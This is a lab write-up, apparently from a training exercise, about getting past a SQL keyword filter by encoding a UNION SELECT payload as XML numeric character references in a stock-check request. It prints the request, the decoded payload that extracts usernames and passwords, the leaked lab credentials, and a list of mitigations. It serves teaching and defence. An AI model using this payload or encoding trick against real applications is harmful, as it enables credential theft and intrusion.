# SQL Injection - XML Encoding Filter Bypass

## Vulnerability Name

SQL injection filter bypass using XML numeric character references.

## Description

The product stock checker accepted XML input and inserted the `storeId` value into a SQL query. A server-side filter blocked obvious SQL keywords, but the XML parser decoded numeric character references before the value reached the database. Encoding the injection as XML entities bypassed the filter and allowed data extraction from the `users` table.

## Exploitation Steps

1. Captured the XML stock-check request in Burp Proxy and sent it to Repeater.
2. Confirmed the normal request returned stock data.
3. Placed a `UNION SELECT` payload inside `<storeId>`.
4. Encoded the SQL payload as XML numeric character references and resent the request.
5. Read the administrator password from the stock-check response, logged in, and confirmed the lab solved.

## Payloads Used

Original XML request:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>1</productId>
  <storeId>1</storeId>
</stockCheck>
```

Decoded SQL payload:

```text
1 UNION SELECT username || '~' || password FROM users
```

Observed response:

```text
administrator~ioby2dnx1vu8h8821a2d
carlos~wwxt3l5jod1l6gog3j4k
wiener~0mdc5awilawgyu2f3n8m
96 units
```

Extracted administrator password:

```text
ioby2dnx1vu8h8821a2d
```

## Mitigation Techniques

1. Use parameterized queries for values parsed from XML.
2. Apply validation after XML decoding, not only before parsing.
3. Avoid blacklist-based SQL keyword filters as a primary defense.
4. Limit database permissions so stock queries cannot read user credentials.
5. Store passwords as strong salted hashes instead of reusable plaintext values.

## Key Learnings

Input filters must account for decoding and parser behavior. Encoded XML entities can transform harmless-looking input into SQL syntax after the filter has already accepted it.
